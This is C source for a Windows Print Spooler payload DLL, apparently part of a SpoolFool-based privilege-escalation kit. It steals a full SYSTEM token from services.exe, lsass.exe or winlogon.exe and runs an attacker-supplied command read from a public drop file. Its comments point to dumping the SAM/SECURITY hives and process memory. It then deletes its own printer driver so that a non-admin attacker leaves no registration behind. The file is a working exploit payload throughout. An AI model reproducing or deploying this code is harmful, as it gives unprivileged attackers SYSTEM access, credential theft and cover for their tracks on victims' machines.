/* SpoolKit payload DLL.
 * Loaded by the Print Spooler (as SYSTEM). The spooler runs with a REDUCED
 * SYSTEM token (no SeBackup/SeDebug/SeRestore/etc. — only SeTcbPrivilege).
 * We leverage SeTcbPrivilege to duplicate a FULL SYSTEM token from
 * services.exe/lsass.exe/winlogon.exe, then run the command (read from a drop
 * file) under that full token, synchronously, in a detached thread. DllMain
 * returns immediately so the spooler's LoadLibrary never blocks or crashes.
 */
#include <windows.h>
#include <tlhelp32.h>
#include <stdio.h>

static DWORD FindSystemPid(const char* name)
{
    HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (snap == INVALID_HANDLE_VALUE) return 0;
    PROCESSENTRY32 pe;
    pe.dwSize = sizeof(pe);
    DWORD pid = 0;
    if (Process32First(snap, &pe))
    {
        do {
            if (_stricmp(pe.szExeFile, name) == 0) { pid = pe.th32ProcessID; break; }
        } while (Process32Next(snap, &pe));
    }
    CloseHandle(snap);
    return pid;
}

/* Duplicate a full-SYSTEM primary token (SeBackupPrivilege etc. present). */
static HANDLE GetFullSystemToken(void)
{
    const char* candidates[] = { "services.exe", "lsass.exe", "winlogon.exe", "csrss.exe" };
    int i;
    for (i = 0; i < 4; i++)
    {
        DWORD pid = FindSystemPid(candidates[i]);
        if (!pid) continue;
        HANDLE hProc = OpenProcess(PROCESS_QUERY_INFORMATION, FALSE, pid);
        if (!hProc) continue;
        HANDLE hTok = NULL;
        if (OpenProcessToken(hProc, TOKEN_DUPLICATE | TOKEN_ASSIGN_PRIMARY | TOKEN_QUERY, &hTok))
        {
            HANDLE hDup = NULL;
            if (DuplicateTokenEx(hTok, MAXIMUM_ALLOWED, NULL, SecurityImpersonation, TokenPrimary, &hDup))
            {
                CloseHandle(hTok);
                CloseHandle(hProc);
                return hDup;
            }
            CloseHandle(hTok);
        }
        CloseHandle(hProc);
    }
    return NULL;
}

/* Spawn a detached SYSTEM process (fallback: current token) running `cmdline`. */
static void SpawnDetached(const char* cmdline)
{
    STARTUPINFOA si;
    PROCESS_INFORMATION pi;
    ZeroMemory(&si, sizeof(si)); si.cb = sizeof(si);
    ZeroMemory(&pi, sizeof(pi));
    HANDLE tok = GetFullSystemToken();
    if (tok)
    {
        CreateProcessAsUserA(tok, NULL, (LPSTR)cmdline, NULL, NULL, FALSE,
                             CREATE_NO_WINDOW, NULL, NULL, &si, &pi);
        CloseHandle(tok);
    }
    else
    {
        CreateProcessA(NULL, (LPSTR)cmdline, NULL, NULL, FALSE,
                       CREATE_NO_WINDOW, NULL, NULL, &si, &pi);
    }
    CloseHandle(pi.hProcess);
    CloseHandle(pi.hThread);
}

/* Delete the driver this DLL was loaded as (read from ~m.drvname). Runs as a
 * detached SYSTEM helper after a short delay, so a non-admin caller (who cannot
 * DeletePrinterDriverEx themselves) leaves no driver registration behind, and
 * so this DLL can be unloaded safely after the helper fires. */
static void CleanupDriver(void)
{
    HANDLE dn = CreateFileA("C:\\Users\\Public\\~m.drvname",
                            GENERIC_READ, FILE_SHARE_READ, NULL,
                            OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
    if (dn == INVALID_HANDLE_VALUE) return;
    char name[256] = {0};
    DWORD n = 0;
    ReadFile(dn, name, sizeof(name) - 1, &n, NULL);
    CloseHandle(dn);
    if (n == 0) return;
    while (n > 0 && (name[n - 1] == '\r' || name[n - 1] == '\n')) name[--n] = 0;
    if (n == 0) return;

    char del[900];
    _snprintf(del, sizeof(del),
              "cmd.exe /c \"timeout /t 2 /nobreak >nul & rundll32 printui.dll,PrintUIEntry /dd /m %s /q\"",
              name);
    SpawnDetached(del);
}

static DWORD WINAPI RunCommand(LPVOID lpParam)
{
    HANDLE hFile;
    DWORD nRead = 0;
    char cmd[2048] = {0};
    char full[2800] = {0};

    hFile = CreateFileA("C:\\Users\\Public\\~m.tmp",
                        GENERIC_READ, FILE_SHARE_READ, NULL,
                        OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
    if (hFile != INVALID_HANDLE_VALUE)
    {
        ReadFile(hFile, cmd, sizeof(cmd) - 1, &nRead, NULL);
        CloseHandle(hFile);
        if (nRead > 0)
        {
            while (nRead > 0 && (cmd[nRead - 1] == '\r' || cmd[nRead - 1] == '\n'))
                cmd[--nRead] = 0;
            if (nRead > 0)
            {
                STARTUPINFOA si;
                PROCESS_INFORMATION pi;
                ZeroMemory(&si, sizeof(si));
                si.cb = sizeof(si);
                ZeroMemory(&pi, sizeof(pi));
                _snprintf(full, sizeof(full),
                          "cmd.exe /c \"%s\" > C:\\Users\\Public\\~m.log 2>&1",
                          cmd);

                /* Prefer a full-SYSTEM token so privilege-gated commands
                 * (reg save SAM/SECURITY, MiniDump, ...) succeed. */
                HANDLE fullTok = GetFullSystemToken();
                BOOL ok = FALSE;
                if (fullTok != NULL)
                {
                    ok = CreateProcessAsUserA(fullTok, NULL, full, NULL, NULL, FALSE,
                                              CREATE_NO_WINDOW, NULL, NULL, &si, &pi);
                    CloseHandle(fullTok);
                }
                if (!ok)
                    ok = CreateProcessA(NULL, full, NULL, NULL, FALSE,
                                        CREATE_NO_WINDOW, NULL, NULL, &si, &pi);

                if (ok)
                {
                    /* spawn marker: written as soon as the process is up */
                    HANDLE d = CreateFileA("C:\\Users\\Public\\~m.done",
                                           GENERIC_WRITE, 0, NULL, CREATE_ALWAYS,
                                           FILE_ATTRIBUTE_NORMAL, NULL);
                    if (d != INVALID_HANDLE_VALUE) CloseHandle(d);

                    /* detached mode (~m.detach present): leave the child running
                     * and return so the spooler can unload this DLL safely. */
                    HANDLE det = CreateFileA("C:\\Users\\Public\\~m.detach",
                                             GENERIC_READ, 0, NULL, OPEN_EXISTING,
                                             FILE_ATTRIBUTE_NORMAL, NULL);
                    if (det != INVALID_HANDLE_VALUE)
                    {
                        CloseHandle(det);
                        CloseHandle(pi.hProcess);
                        CloseHandle(pi.hThread);
                        CleanupDriver();
                        return 0;
                    }

                    WaitForSingleObject(pi.hProcess, INFINITE);
                    CloseHandle(pi.hProcess);
                    CloseHandle(pi.hThread);

                    CleanupDriver();

                    /* completion marker */
                    HANDLE f = CreateFileA("C:\\Users\\Public\\~m.fin",
                                           GENERIC_WRITE, 0, NULL, CREATE_ALWAYS,
                                           FILE_ATTRIBUTE_NORMAL, NULL);
                    if (f != INVALID_HANDLE_VALUE) CloseHandle(f);
                }
            }
        }
    }

    return 0;
}

BOOL WINAPI DllMain(HINSTANCE hinstDLL, DWORD fdwReason, LPVOID lpvReserved)
{
    /* Run the payload synchronously inside DllMain. The SpoolFool copy-files loader
     * (localspl!SplLoadLibraryTheCopyFileModule) frees this DLL as soon as DllMain
     * returns, because it only wants a copy-files module entry point, which we do not
     * export. A background thread (CreateThread) would therefore continue executing in
     * unmapped memory and crash spoolsv.exe (faulting module: <name>_unloaded, BEX64).
     * Doing the work inline guarantees it completes before the unload. */
    if (fdwReason == DLL_PROCESS_ATTACH)
        RunCommand(NULL);
    return TRUE;
}
